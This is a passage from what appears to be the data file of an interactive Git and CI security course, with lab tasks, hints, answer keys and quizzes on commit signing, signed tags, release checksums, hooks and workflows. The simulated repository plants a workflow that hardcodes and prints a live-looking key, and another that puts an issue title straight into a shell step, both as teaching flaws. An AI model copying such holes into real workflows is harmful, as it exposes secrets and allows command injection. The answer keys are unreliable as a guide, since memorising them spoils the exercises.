already have an SSH key, and Git can use it for signatures too. The value for the key is the public file. Git finds the private one next to it.",answer:{cmds:["git config --global gpg.format ssh","git config --global user.signingkey ~/.ssh/id_ed25519.pub","git config --global commit.gpgsign true"]},titleHtml:"Set Git up to sign with your SSH key, always",detailHtml:"Three settings: the format, the key, and always."},{id:"undo",title:"Take back the commit that is not from Mary, with a signed commit of your own",type:"simulated_state",condition:"fileLike(/home/learner/berth-board, HEAD, check.conf, /check_names=yes/) && signed(/home/learner/berth-board, HEAD) && anymsgLike(/home/learner/berth-board, HEAD, /^Revert/)",see:{t:"Check",id:"s-check"},near:[{k:"if",cond:"fileLike(/home/learner/berth-board, HEAD, check.conf, /check_names=yes/) && !signed(/home/learner/berth-board, HEAD)",html:"Reverted, but not signed. With the three settings in place: <code>git commit --amend --no-edit -S</code>."},{k:"if",cond:"git-editor",html:"If an editor is open: save with Ctrl+O, Enter, and leave with Ctrl+X."}],hints:["<code>git revert</code> with the hash of the fake commit.","<code>git revert --no-edit dcefe22</code>"],learnHtml:"The commit is on the server and others have it, so you do not delete it. Revert makes the undo visible, and your signature says who did it. Look at the result with <code>git log --show-signature -1</code>.",answer:{cmds:["git revert --no-edit dcefe22"]},titleHtml:"Take back the commit that is not from Mary, with a signed commit of your own"},{id:"badge",title:"Add your key to Boatyard as a signing key, and push. Your commit gets the badge Verified",type:"simulated_state",condition:"verifiedhead(harbourline/berth-board, main) && fileLike(hub:harbourline/berth-board, main, check.conf, /check_names=yes/)",see:{t:"Sign",id:"s-sign"},near:[{k:"if",cond:"hub-signkey && !fileLike(hub:harbourline/berth-board, main, check.conf, /check_names=yes/)",html:"The key is there. Now <code>git push</code>."},{k:"if",cond:"hub-key && !hub-signkey",html:"That was an authentication key. Add it once more, with the type Signing Key."},{k:"if",cond:"fileLike(hub:harbourline/berth-board, main, check.conf, /check_names=yes/) && !hub-signkey",html:"Pushed. Boatyard shows Unverified, because it does not know your signing key yet."}],hints:["On Boatyard: your picture, Settings, SSH and signing keys. Choose Signing Key as the type.","The key is the content of <code>~/.ssh/id_ed25519.pub</code>. The button Read a file of this computer fetches it. Then <code>git push</code>.","Open <code>boatyard.example/settings/keys</code>. Choose the key type Signing Key. Use Read a file of this computer and take <code>id_ed25519.pub</code>. Click Add SSH key. Run <code>git push</code> in the terminal."],learnHtml:"Boatyard knows your key for the connection already. For signatures it needs a second entry, because the two rights are separate. After the push, look at the list of commits: two rows without a badge remain, and you know both stories.",answer:{steps:["Open <code>boatyard.example/settings/keys</code>.","Choose the key type Signing Key.","Use Read a file of this computer and take <code>id_ed25519.pub</code>.","Click Add SSH key.","Run <code>git push</code> in the terminal."]},titleHtml:"Add your key to Boatyard as a signing key, and push. Your commit gets the badge Verified"},{id:"tag",title:"Make the signed tag `v2.0.0` with a message, and push it",type:"simulated_state",condition:"tag(hub:harbourline/berth-board, v2.0.0, annotated) && signedtag(hub:harbourline/berth-board, v2.0.0)",see:{t:"Tags",id:"s-tags"},near:[{k:"if",cond:"tag(/home/learner/berth-board, v2.0.0) && !signedtag(/home/learner/berth-board, v2.0.0)",html:"The tag is not signed. It is not published yet, so you may replace it: <code>git tag -d v2.0.0</code>, then <code>git tag -s v2.0.0 -m &quot;...&quot;</code>."},{k:"if",cond:"signedtag(/home/learner/berth-board, v2.0.0) && !tag(hub:harbourline/berth-board, v2.0.0)",html:"The tag is only here. <code>git push origin v2.0.0</code>."}],hints:["<code>git tag -s v2.0.0 -m</code> and a message.","Then push the tag by its name.","<code>git tag -s v2.0.0 -m &quot;The column since is now called arrival&quot;</code>, then <code>git push origin v2.0.0</code>."],learnHtml:"A signed tag covers the whole history below it, because every commit contains the hash of its parent. One signature protects everything. Remember that a normal push leaves tags at home.",answer:{cmds:['git tag -s v2.0.0 -m "The column since is now called arrival"',"git push origin v2.0.0"]},titleHtml:"Make the signed tag <code>v2.0.0</code> with a message, and push it"},{id:"arch",title:"Pack exactly this version into `~/release/berth-board-2.0.0.tar.gz`, so that everything lies in a folder `berth-board-2.0.0` inside",type:"simulated_state",condition:"exists(/home/learner/release/berth-board-2.0.0.tar.gz) && typed(/^git archive\\b.*--prefix[= ]\\S*berth-board-2\\.0\\.0\\//)",see:{t:"Build a release",id:"s-build-a-release"},near:[{k:"cmd",re:"^git archive (?!.*--prefix)",fl:"",html:"Without a prefix, unpacking scatters the files. Add <code>--prefix=berth-board-2.0.0/</code>."},{k:"cmd",re:"--prefix=\\S*[^\\/] ",fl:"",html:"The prefix needs a slash at the end, otherwise it becomes part of the file names."},{k:"cmd",re:"^tar ",fl:"",html:"That would pack your folder, with everything in it. <code>git archive</code> takes exactly the version of the tag."}],hints:["Make the folder <code>~/release</code> first. The command is <code>git archive</code>.","It needs <code>--prefix=berth-board-2.0.0/</code> with a slash at the end, <code>-o</code> with the file, and the tag.","<code>mkdir -p ~/release</code>, then <code>git archive --prefix=berth-board-2.0.0/ -o ~/release/berth-board-2.0.0.tar.gz v2.0.0</code>."],learnHtml:"The archive comes from the tag, not from your folder. So nothing slips in: no log files, no notes, no half finished work. The folder inside has the version in its name, as people expect it.",answer:{cmds:["mkdir -p ~/release","git archive --prefix=berth-board-2.0.0/ -o ~/release/berth-board-2.0.0.tar.gz v2.0.0"]},titleHtml:"Pack exactly this version into <code>~/release/berth-board-2.0.0.tar.gz</code>, so that everything lies in a folder <code>berth-board-2.0.0</code> inside"},{id:"sums",title:"Write the SHA-256 checksum of the archive into `~/release/SHA256SUMS`, and test it",type:"simulated_state",condition:"has(/home/learner/release/SHA256SUMS, /^[0-9a-f]{64}  \\.?\\/?berth-board-2\\.0\\.0\\.tar\\.gz$/m) && said(/^sha256sum .*(-c|--check)/, /berth-board-2\\.0\\.0\\.tar\\.gz: OK/)",see:{t:"Build a release",id:"s-build-a-release"},near:[{k:"if",cond:"has(/home/learner/release/SHA256SUMS, /\\/home\\//)",html:"Your path is in the list, and it exists only on your computer. <code>cd ~/release</code> first, and use only the file name."},{k:"if",cond:"exists(/home/learner/release/SHA256SUMS)",html:"The list is there. Test it: <code>sha256sum -c SHA256SUMS</code>."}],hints:["<code>cd ~/release</code>. The command is <code>sha256sum</code>, and its output goes into a file.","<code>sha256sum berth-board-2.0.0.tar.gz &gt; SHA256SUMS</code>. The option <code>-c</code> tests a list.","<code>cd ~/release</code>, <code>sha256sum berth-board-2.0.0.tar.gz &gt; SHA256SUMS</code>, <code>sha256sum -c SHA256SUMS</code>."],learnHtml:"With the checksum, everybody can see whether the file arrived in one piece. Go into the folder first, so that the list contains only the name of the file and not your path.",answer:{cmds:["cd ~/release","sha256sum berth-board-2.0.0.tar.gz > SHA256SUMS","sha256sum -c SHA256SUMS"]},titleHtml:"Write the SHA-256 checksum of the archive into <code>~/release/SHA256SUMS</code>, and test it"},{id:"pub",title:"Publish the release on Boatyard: tag `v2.0.0`, some notes, and both files",type:"simulated_state",condition:"released(harbourline/berth-board, v2.0.0, berth-board-2.0.0.tar.gz, SHA256SUMS)",see:{t:"Build a release",id:"s-build-a-release"},near:[{k:"if",cond:"hub-release && !released(harbourline/berth-board, v2.0.0, berth-board-2.0.0.tar.gz, SHA256SUMS)",html:"There is a release, but not with this tag and both files. The site does not let you publish a second one for the same tag, so use Reset only if you want to practise it again."}],hints:["On Boatyard, open the repository, then Releases below the files, then Draft a new release.","Type the tag <code>v2.0.0</code>. With the button Attach a file from this computer, add both files from <code>~/release</code>, one after the other.","Open <code>boatyard.example/harbourline/berth-board/releases/new</code>. Type <code>v2.0.0</code> as the tag. Write some notes. Attach <code>berth-board-2.0.0.tar.gz</code> and <code>SHA256SUMS</code>. Click Publish release."],learnHtml:"The release page is what other people see. Write for them: what is new, what must they change? The renamed column belongs at the top.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/releases/new</code>.","Type <code>v2.0.0</code> as the tag.","Write some notes.","Attach <code>berth-board-2.0.0.tar.gz</code> and <code>SHA256SUMS</code>.","Click Publish release."]},titleHtml:"Publish the release on Boatyard: tag <code>v2.0.0</code>, some notes, and both files"},{id:"dl",title:"Now you are the customer. In `~/Downloads/pump` lies a release of somebody else. Which file is not the one that was published?",type:"answer_submitted",prompt:"File name",accept:["pump-1.4.0-arm.bin"],see:{t:"Verify a download",id:"s-verify-a-download"},near:[{k:"ans",v:"pump-1.4.0-linux.bin",html:"This one says OK. Look for FAILED."}],hints:["<code>cd ~/Downloads/pump</code>. There is a list called SHA256SUMS.","<code>sha256sum -c SHA256SUMS</code>","The line with FAILED is <strong>pump-1.4.0-arm.bin</strong>."],learnHtml:"Now the other side. Before you start a program from the internet, compare it with the list of its publisher. One command checks all files. A failed line means: do not run it, delete it, and ask.",answer:{v:"pump-1.4.0-arm.bin"},titleHtml:"Now you are the customer. In <code>~/Downloads/pump</code> lies a release of somebody else. Which file is not the one that was published?"}],flags:[],quiz:[{id:"q1",prompt:"Version 1.4.2 becomes 1.5.0. What does that promise?",options:["Something new, and nothing old is broken","Everything is different","Only repairs, so you can install it without reading","Nothing at all"],correct:0,explanation:"In semantic versioning, the three numbers are major, minor and patch. The middle one stands for new functions that stay compatible.",promptHtml:"Version 1.4.2 becomes 1.5.0. What does that promise?",optionsHtml:["Something new, and nothing old is broken","Everything is different","Only repairs, so you can install it without reading","Nothing at all"],explHtml:"In semantic versioning, the three numbers are major, minor and patch. The middle one stands for new functions that stay compatible."},{id:"q2",prompt:"What does the badge Verified on a commit prove?",options:["The tests have passed","It was signed with a key of this account","The author has shown a passport","The code has been checked and has no known security holes"],correct:1,explanation:"It says who, not how good. If somebody steals the key and the account, the badge is still there.",promptHtml:"What does the badge Verified on a commit prove?",optionsHtml:["The tests have passed","It was signed with a key of this account","The author has shown a passport","The code has been checked and has no known security holes"],explHtml:"It says who, not how good. If somebody steals the key and the account, the badge is still there."},{id:"q3",prompt:"SHA256SUMS lies on the same server as the download. An attacker controls the server. What are the checksums worth?",options:["Nothing, because he can change both","A lot, because nobody can calculate a SHA-256 backwards","Enough, if the file has the right date","They stop him, because they are signed"],correct:0,explanation:"Checksums find damaged downloads. Against an attacker you need a signature, made with a key that is not on the server.",promptHtml:"SHA256SUMS lies on the same server as the download. An attacker controls the server. What are the checksums worth?",optionsHtml:["Nothing, because he can change both","A lot, because nobody can calculate a SHA-256 backwards","Enough, if the file has the right date","They stop him, because they are signed"],explHtml:"Checksums find damaged downloads. Against an attacker you need a signature, made with a key that is not on the server."},{id:"q4",prompt:"Why should you never move a tag that is already published?",options:["The same name would then mean different code","Git forbids it, and the repository would be damaged","The older versions would be deleted","It costs money on most sites"],correct:0,explanation:"A version must stay what it was. If something is wrong with 2.0.0, publish 2.0.1. Attackers move tags on purpose, as you will see in lab 14.",promptHtml:"Why should you never move a tag that is already published?",optionsHtml:["The same name would then mean different code","Git forbids it, and the repository would be damaged","The older versions would be deleted","It costs money on most sites"],explHtml:"A version must stay what it was. If something is wrong with 2.0.0, publish 2.0.1. Attackers move tags on purpose, as you will see in lab 14."},{id:"q5",prompt:"Where does your private signing key belong?",options:["On the hosting site, so that it can check your signatures","In the repository, in a hidden folder","In an email to the team","On your computer, protected with a passphrase"],correct:3,explanation:"The site and your colleagues need only the public half.",promptHtml:"Where does your private signing key belong?",optionsHtml:["On the hosting site, so that it can check your signatures","In the repository, in a hidden folder","In an email to the team","On your computer, protected with a passphrase"],explHtml:"The site and your colleagues need only the public half."}],groups:[{title:"The next number",checks:["desc","sem"]},{title:"Who was it really?",checks:["trust","fake","setup","undo","badge"]},{title:"Publish",checks:["tag","arch","sums","pub","dl"]}],walk:`<ol>
<li>Ask <code>git describe</code>.</li>
<li>Choose the next number.</li>
<li>Set the list of trusted keys and look at the log.</li>
<li>Find the commit without a signature.</li>
<li>Set up signing.</li>
<li>Revert the fake commit, signed.</li>
<li>Add your signing key on Boatyard and push.</li>
<li>Make a signed tag and push it.</li>
<li>Build the archive.</li>
<li>Write and test the checksum.</li>
<li>Publish the release.</li>
<li>Check a foreign download.</li>
</ol>
`,lessonHtml:`<p>At some point, others use your work. Then they need a fixed version with a clear name, and a way to know that it really comes from you. Tags, signatures and checksums are the tools for that.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Name versions so that others can plan</li>
<li>Lightweight, annotated and signed tags</li>
<li>Sign commits with your SSH key, and check signatures</li>
<li>Build a release and publish it with checksums</li>
<li>Verify what you download</li>
</ul>
<h2 id="s-version-numbers">Version numbers</h2>
<p>Most projects use <strong>semantic versioning</strong>: three numbers, <code>major.minor.patch</code>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Change</th>
<th>Example</th>
<th>Number</th>
</tr>
</thead>
<tbody><tr>
<td>repair, nothing else changes</td>
<td>wrong order of columns</td>
<td>1.0.0 → 1.0.<strong>1</strong></td>
</tr>
<tr>
<td>something new, the old still works</td>
<td>a new option</td>
<td>1.0.1 → 1.<strong>1</strong>.0</td>
</tr>
<tr>
<td>something that worked before does not work any more</td>
<td>a renamed column</td>
<td>1.1.0 → <strong>2</strong>.0.0</td>
</tr>
</tbody></table></div>
<p>After a step, the numbers to the right go back to zero. Test versions get a suffix: <code>2.0.0-rc.1</code>, for release candidate. For people who use your software, the first number is the important one: read before you update.</p>
<h2 id="s-tags">Tags</h2>
<p>A <strong>tag</strong> is a name for a commit that does not move.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Makes</th>
</tr>
</thead>
<tbody><tr>
<td><code>git tag v2.0.0</code></td>
<td>a <strong>lightweight</strong> tag: only a name</td>
</tr>
<tr>
<td><code>git tag -a v2.0.0 -m &quot;...&quot;</code></td>
<td>an <strong>annotated</strong> tag: an object with author, date and message</td>
</tr>
<tr>
<td><code>git tag -s v2.0.0 -m &quot;...&quot;</code></td>
<td>an annotated and <strong>signed</strong> tag. The right one for releases</td>
</tr>
</tbody></table></div>
<pre><code class="language-bash">git tag                       # list
git show v2.0.0               # look at one
git push origin v2.0.0        # a normal push does not take tags with it
git describe                  # v1.0.1-4-g7c2d9e1: 4 commits after v1.0.1, at commit 7c2d9e1
</code></pre>
<p>A published tag is a promise. Do not move or delete it. If something is wrong, publish the next number.</p>
<h2 id="s-the-problem-names-are-only-text">The problem: names are only text</h2>
<p>In lab 1 you typed your own name into the configuration. You could have typed any name:</p>
<pre><code class="language-bash">git -c user.name=&quot;Mary Oakley&quot; -c user.email=mary@harbourline.lab commit ...
</code></pre>
<p>The log then shows Mary as the author. On a hosting site, even her picture appears. A <strong>signature</strong> ends this game: it is calculated with a private key that only Mary has, and everybody can check it with her public key.</p>
<h2 id="s-sign">Sign</h2>
<p>Since Git 2.34 (2021), you can sign with the same kind of <strong>SSH key</strong> that you use for the connection:</p>
<pre><code class="language-bash">git config --global gpg.format ssh
git config --global user.signingkey ~/.ssh/id_ed25519.pub
git config --global commit.gpgsign true
git config --global tag.gpgsign true
</code></pre>
<p>After that, every commit is signed. For a single one, use <code>git commit -S</code>. The older way with <strong>GPG</strong> keys works too, but is more work.</p>
<p>The hosting site can show a badge <strong>Verified</strong>. For that, it must know your public key as a <strong>signing key</strong> (Settings, SSH and signing keys). This is a separate entry, even if it is the same key as for the connection. The address in the commit must be that of your account.</p>
<h2 id="s-check">Check</h2>
<p>Your own Git needs a list of keys that you trust, one line for each:</p>
<pre><code>mary@harbourline.lab ssh-ed25519 AAAAC3Nza...
paige@harbourline.lab ssh-ed25519 AAAAC3Nza...
</code></pre>
<pre><code class="language-bash">git config --global gpg.ssh.allowedSignersFile ~/team-keys.txt
git log --show-signature
git verify-commit HEAD
git verify-tag v2.0.0
git log --format=&#39;%h %G? %an %s&#39;
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th><code>%G?</code></th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>G</code></td>
<td>good signature of a known key</td>
</tr>
<tr>
<td><code>U</code></td>
<td>good signature, but the key is not in your list</td>
</tr>
<tr>
<td><code>B</code></td>
<td>bad: the content was changed after signing</td>
</tr>
<tr>
<td><code>N</code></td>
<td>no signature</td>
</tr>
</tbody></table></div>
<p><strong>No signature</strong> does not prove a fake. Perhaps somebody has not set it up. But if a person signs everything, one commit without a signature is a reason to ask. Do it on another channel, for example by phone.</p>
<h2 id="s-build-a-release">Build a release</h2>
<p>A release is a tag with notes and files. Build the files from the tag, not from your folder, where unfinished work may lie:</p>
<pre><code class="language-bash">mkdir -p ~/release
git archive --prefix=berth-board-2.0.0/ -o ~/release/berth-board-2.0.0.tar.gz v2.0.0
cd ~/release
sha256sum berth-board-2.0.0.tar.gz &gt; SHA256SUMS
sha256sum -c SHA256SUMS
</code></pre>
<p><code>--prefix</code> puts everything into one folder, so that unpacking does not scatter files. The history and ignored files are not inside.</p>
<p>On the site: <strong>Releases</strong>, <em>Draft a new release</em>, choose the tag, write what is new, what was repaired, and what others must change. Attach the files.</p>
<h2 id="s-verify-a-download">Verify a download</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Check</th>
<th>Protects against</th>
</tr>
</thead>
<tbody><tr>
<td><code>sha256sum -c SHA256SUMS</code></td>
<td>damaged or swapped files, <strong>if</strong> the list itself is right</td>
</tr>
<tr>
<td>a signature on the list or the tag</td>
<td>also against somebody who controls the download server</td>
</tr>
</tbody></table></div>
<p>In 2016, attackers changed the download page of a well-known Linux distribution. Its image had a back door, and they had changed the checksum on the page as well. Only people who checked the <strong>signature</strong> could notice.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>The signatures here are simulated: they work, but they are not cryptographically strong. The commands and settings are the real ones.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://semver.org/" target="_blank" rel="noopener noreferrer">Semantic Versioning 2.0.0</a></li>
<li><a href="https://git-scm.com/book/en/v2/Git-Tools-Signing-Your-Work" target="_blank" rel="noopener noreferrer">Pro Git: Signing Your Work</a></li>
<li><a href="https://docs.github.com/en/authentication/managing-commit-signature-verification/displaying-verification-statuses-for-all-of-your-commits" target="_blank" rel="noopener noreferrer">Displaying verification statuses for commits, GitHub Docs</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"12-automation",title:"Hooks and workflows",summary:"Let a machine check every commit, first on your own computer and then on the server, and see how a workflow can be tricked into running the words of a stranger.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["git","hooks","workflows","ci","injection"],objectives:["Write a hook and share it with the team","Write a workflow and read its log","Use secrets without showing them","Recognise and repair script injection","Give a workflow the smallest rights"],standards:{owasp:["CICD-SEC-4","CICD-SEC-5","CICD-SEC-6"],cwe:["CWE-78","CWE-94","CWE-798"],nist:["SP 800-218","SP 800-204D"],mitre_attack:["T1677"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","boatyard","editor","gitgraph","files","guide"],open:["boatyard","terminal"],banner:!1,notify:{title:"From: Paige Riley",body:"We have a test script, and everybody forgets to run it. Please let the machine do it. While you are there: look at our two old workflows. I have a bad feeling about them.",icon:"boatyard"},git:{ssh:!0,tab:"hist",hub:{at:"/harbourline/berth-board/actions",repos:[{name:"harbourline/berth-board",desc:"Which ship lies at which berth of Harbourline",collab:{mary:"admin",paige:"write",martin:"write",learner:"admin"},steps:[{c:"Add the berth list",by:"mary",days:60,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Sandpiper,2026-10-19
3,Kestrel,2026-11-13
`,"README.md":`# Berth board

Run \`./test.sh\` before you commit. Please!
`}},{c:"Add a test for the berth list",by:"paige",days:40,f:{"test.sh":{mode:"100644",data:`#!/usr/bin/env bash
# every line of the list needs three fields, and a berth only once
set -euo pipefail
cd "$(dirname "$0")"
bad=$(awk -F, 'NF != 3' berths.csv)
if [ -n "$bad" ]; then echo "FAIL: not three fields: $bad"; exit 1; fi
dup=$(cut -d, -f1 berths.csv | sort | uniq -d)
if [ -n "$dup" ]; then echo "FAIL: listed twice: $dup"; exit 1; fi
echo "all good"
`}}},{c:"Tell the display about new versions",by:"martin",days:30,f:{".boatyard/workflows/announce.yml":`name: Announce
on:
  push:
    branches: [main]
jobs:
  announce:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Tell the display
        env:
          BOARD_KEY: "tp_live_hK3v9QmZ7xWb2LrT5yNc8PdA"
        run: |
          echo "Sending with the key $BOARD_KEY"
          echo "new version: $(git log -1 --format=%s)"
`}},{c:"Greet everybody who opens an issue",by:"martin",days:29,f:{".boatyard/workflows/greet.yml":`name: Greet
on:
  issues:
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - name: Say hello
        run: |
          echo "Thank you for the issue: \${{ boatyard.event.issue.title }}"
`}}]}]},repos:[{path:"/home/learner/berth-board",clone:"hub:harbourline/berth-board",url:"git@boatyard.example:harbourline/berth-board.git"}]}},checks:[{id:"hook",title:"Write the hook `.git/hooks/pre-commit` that runs `bash test.sh`, and make it executable",type:"simulated_state",condition:"has(/home/learner/berth-board/.git/hooks/pre-commit, /^#!.*sh[\\s\\S]*test\\.sh/) && canrun(/home/learner/berth-board/.git/hooks/pre-commit)",see:{t:"Hooks on your computer",id:"s-hooks-on-your-computer"},near:[{k:"if",cond:"has(/home/learner/berth-board/.git/hooks/pre-commit, /test\\.sh/)",html:"The content is right. Git runs it only if it is executable: <code>chmod +x .git/hooks/pre-commit</code>."},{k:"if",cond:"exists(/home/learner/berth-board/.git/hooks/pre-commit.sh)",html:"The name must be exactly <code>pre-commit</code>, without <code>.sh</code>."}],hints:["The file is <code>.git/hooks/pre-commit</code>. It needs a shebang line, and the line that runs the test.","<code>printf &#39;#!/usr/bin/env bash\\nbash test.sh\\n&#39; &gt; .git/hooks/pre-commit</code>","After that: <code>chmod +x .git/hooks/pre-commit</code>."],learnHtml:"From now on, Git runs the test before each commit. If the test fails, there is no commit. You find out in one second, not after the push.",answer:{cmds:["printf '#!/usr/bin/env bash\\nbash test.sh\\n' > .git/hooks/pre-commit","chmod +x .git/hooks/pre-commit"]},titleHtml:"Write the hook <code>.git/hooks/pre-commit</code> that runs <code>bash test.sh</code>, and make it executable"},{id:"stop",title:"Prove that it works: add a second line for berth 3 to `berths.csv`, and try to commit it",type:"simulated_state",condition:"git-hook-stop == pre-commit",see:{t:"Hooks on your computer",id:"s-hooks-on-your-computer"},near:[{k:"if",cond:"anymsgLike(/home/learner/berth-board, HEAD, /Tern/)",html:"The commit went through. Is the hook executable, and does the file have two lines for berth 3? Take the commit back with <code>git reset HEAD~1</code>."},{k:"cmd",re:"--no-verify",fl:"",html:"That option skips the hook. Try without it."}],hints:["Add a line that starts with 3 to <code>berths.csv</code>, stage it, and commit.","<code>echo &quot;3,Tern,2026-11-18&quot; &gt;&gt; berths.csv</code>, then <code>git commit -am &quot;Add Tern&quot;</code>."],learnHtml:"A test that has never failed proves nothing. So you make a mistake on purpose. The hook says why it stops, and your staged change stays where it is.",answer:{cmds:['echo "3,Tern,2026-11-18" >> berths.csv','git commit -am "Add Tern"']},titleHtml:"Prove that it works: add a second line for berth 3 to <code>berths.csv</code>, and try to commit it"},{id:"skip",title:"Hooks are only a help. With which option does `git commit` skip this hook?",detail:"Do not leave the bad line in the file afterwards: `git restore --staged --worktree berths.csv`.",type:"answer_submitted",prompt:"Option",accept:["--no-verify","-n","no-verify"],see:{t:"Hooks on your computer",id:"s-hooks-on-your-computer"},near:[{k:"ans",v:"--force",html:"That exists for push. For commit, it is about verifying."}],hints:["Look into the manual: <code>git help commit</code>, or the table in the lesson.","The hook verifies the commit. You say that it should not.","The option is <strong>--no-verify</strong>."],learnHtml:"Everybody can go past a hook, in one word. That is not a mistake in Git. The hook is a friend that reminds you. Whoever must be stopped, must be stopped on the server.",answer:{v:"--no-verify"},titleHtml:"Hooks are only a help. With which option does <code>git commit</code> skip this hook?",detailHtml:"Do not leave the bad line in the file afterwards: <code>git restore --staged --worktree berths.csv</code>."},{id:"share",title:"`.git` is not part of the repository, so your colleagues do not get the hook. Move it to a tracked folder `.githooks`, tell Git to look there, and commit it",type:"simulated_state",condition:"gitconfLike(/home/learner/berth-board, core.hookspath, /\\.githooks/) && intree(/home/learner/berth-board, HEAD, .githooks/pre-commit)",see:{t:"Hooks on your computer",id:"s-hooks-on-your-computer"},near:[{k:"if",cond:"git-hook-stop == pre-commit && changed(/home/learner/berth-board, berths.csv)",html:"The bad line is still in <code>berths.csv</code>, so the hook stops this commit too. <code>git restore --staged --worktree berths.csv</code>."},{k:"if",cond:"gitconfLike(/home/learner/berth-board, core.hookspath, /githooks/) && !exists(/home/learner/berth-board/.githooks/pre-commit)",html:"The setting is right, but the folder has no <code>pre-commit</code>. Move the file there."}],hints:["Make the folder <code>.githooks</code>, and move the file into it with <code>mv</code>.","The setting is <code>core.hooksPath</code>. Set it for this repository, to <code>.githooks</code>.","<code>mkdir .githooks</code>, <code>mv .git/hooks/pre-commit .githooks/</code>, <code>git config core.hooksPath .githooks</code>, <code>git add .githooks</code>, <code>git commit -m &quot;Share the hook that runs the test&quot;</code>."],learnHtml:"A tracked folder goes to everybody with the next pull. Each person still has to switch it on once, and that is good: you decide yourself which foreign code runs on your computer.",answer:{cmds:["git restore --staged --worktree berths.csv","mkdir .githooks","mv .git/hooks/pre-commit .githooks/","git config core.hooksPath .githooks","git add .githooks",'git commit -m "Share the hook that runs the test"']},titleHtml:"<code>.git</code> is not part of the repository, so your colleagues do not get the hook. Move it to a tracked folder <code>.githooks</code>, tell Git to look there, and commit it"},{id:"flow",title:"Now the server. On a branch `ci`, write the workflow `.boatyard/workflows/test.yml` that runs `./test.sh` for every push and every pull request. Push the branch",type:"simulated_state",condition:"fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/test.yml, /jobs:[\\s\\S]*test\\.sh/) && runs(harbourline/berth-board, ci)",see:{t:"Workflows on the server",id:"s-workflows-on-the-server"},near:[{k:"if",cond:"branch(hub:harbourline/berth-board, ci) && !runs(harbourline/berth-board, ci)",html:"The branch is there, but nothing has run. Is the file in <code>.boatyard/workflows/</code>, and does it have <code>on: [push, pull_request]</code>?"},{k:"if",cond:"exists(/home/learner/berth-board/.boatyard/workflows/test.yml) && untracked(/home/learner/berth-board, .boatyard/workflows/test.yml)",html:"The file is written. Add, commit and push it."},{k:"if",cond:"run(harbourline/berth-board, .boatyard/workflows/test.yml, failure)",html:"Boatyard cannot read the file. Open the run under Actions: it names the line."}],hints:["<code>git switch -c ci</code>, then <code>mkdir -p .boatyard/workflows</code> and write <code>test.yml</code> in the editor.","It needs <code>name</code>, <code>on: [push, pull_request]</code>, and one job with the steps <code>uses: actions/checkout@v4</code> and <code>run: ./test.sh</code>.","Copy the example from the lesson. Then <code>git add .boatyard</code>, <code>git commit -m &quot;Run the test on the server&quot;</code>, <code>git push -u origin ci</code>."],learnHtml:"The server runs the same test, for everybody, and nobody can skip it. The file is YAML: every level is two spaces further in. The example in the lesson is nearly what you need.",answer:{cmds:["git switch -c ci","printf 'name: Test\\non: [push, pull_request]\\njobs:\\n  test:\\n    runs-on: ubuntu-latest\\n    steps:\\n      - uses: actions/checkout@v4\\n      - name: Check the berth list\\n        run: ./test.sh\\n' > .boatyard/workflows/test.yml","git add .boatyard",'git commit -m "Run the test on the server"',"git push -u origin ci"]},titleHtml:"Now the server. On a branch <code>ci</code>, write the workflow <code>.boatyard/workflows/test.yml</code> that runs <code>./test.sh</code> for every push and every pull request. Push the branch"},{id:"code",title:"Open the run under Actions. It has failed, although the test is fine. With which exit code?",type:"answer_submitted",prompt:"Number",accept:["126"],see:{t:"When it fails",id:"s-when-it-fails"},near:[{k:"ans",v:"1",html:"That would be a failed test. Look at the last line of the red step."},{k:"ans",v:"127",html:"That would be command not found. Look again at the last line."}],hints:["On Boatyard: Actions, the newest run, and the red step.","The last line says: Process completed with exit code, and a number.","The code is <strong>126</strong>. Above it stands Permission denied."],learnHtml:"Your hook said all good, and the server says no. This happens often, because the server is a different computer. The log shows exactly what it did. Read the red step from top to bottom.",answer:{v:"126"},titleHtml:"Open the run under Actions. It has failed, although the test is fine. With which exit code?"},{id:"exec",title:"The server cannot execute the file. Give `test.sh` the executable bit, in Git too, and push until the run is green",type:"simulated_state",condition:"run(harbourline/berth-board, ci, success)",see:{t:"When it fails",id:"s-when-it-fails"},near:[{k:"if",cond:"mode(/home/learner/berth-board/test.sh, 755) && changed(/home/learner/berth-board, test.sh)",html:"Git sees the new mode. Commit and push it."},{k:"if",cond:"run(harbourline/berth-board, ci, failure)",html:"Still red? Open the newest run and read the red step again."}],hints:["<code>chmod +x test.sh</code>, and look at <code>git diff</code>. Only the mode is different.","Then add, commit and push.","<code>chmod +x test.sh</code>, <code>git commit -am &quot;Make the test executable&quot;</code>, <code>git push</code>."],learnHtml:"Git remembers whether a file may be executed. This one was committed without the bit. With <code>bash test.sh</code> you never noticed, but <code>./test.sh</code> needs it. Change the file, not the workflow, then it works for everybody.",answer:{cmds:["chmod +x test.sh",'git commit -am "Make the test executable"',"git push"]},titleHtml:"The server cannot execute the file. Give <code>test.sh</code> the executable bit, in Git too, and push until the run is green"},{id:"sec",title:"`announce.yml` contains a real key, and its log prints it. Save the key on Boatyard as the secret `BOARD_KEY`, and use the secret in the file. Push to `ci`",type:"simulated_state",condition:"secret(harbourline/berth-board, BOARD_KEY) && fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/announce.yml, /\\$\\{\\{\\s*secrets\\.BOARD_KEY\\s*\\}\\}/) && !fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/announce.yml, /tp_live_/)",see:{t:"Secrets",id:"s-secrets"},near:[{k:"if",cond:"secret(harbourline/berth-board, BOARD_KEY) && fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/announce.yml, /tp_live_/)",html:"The secret is saved. The file on the branch <code>ci</code> still 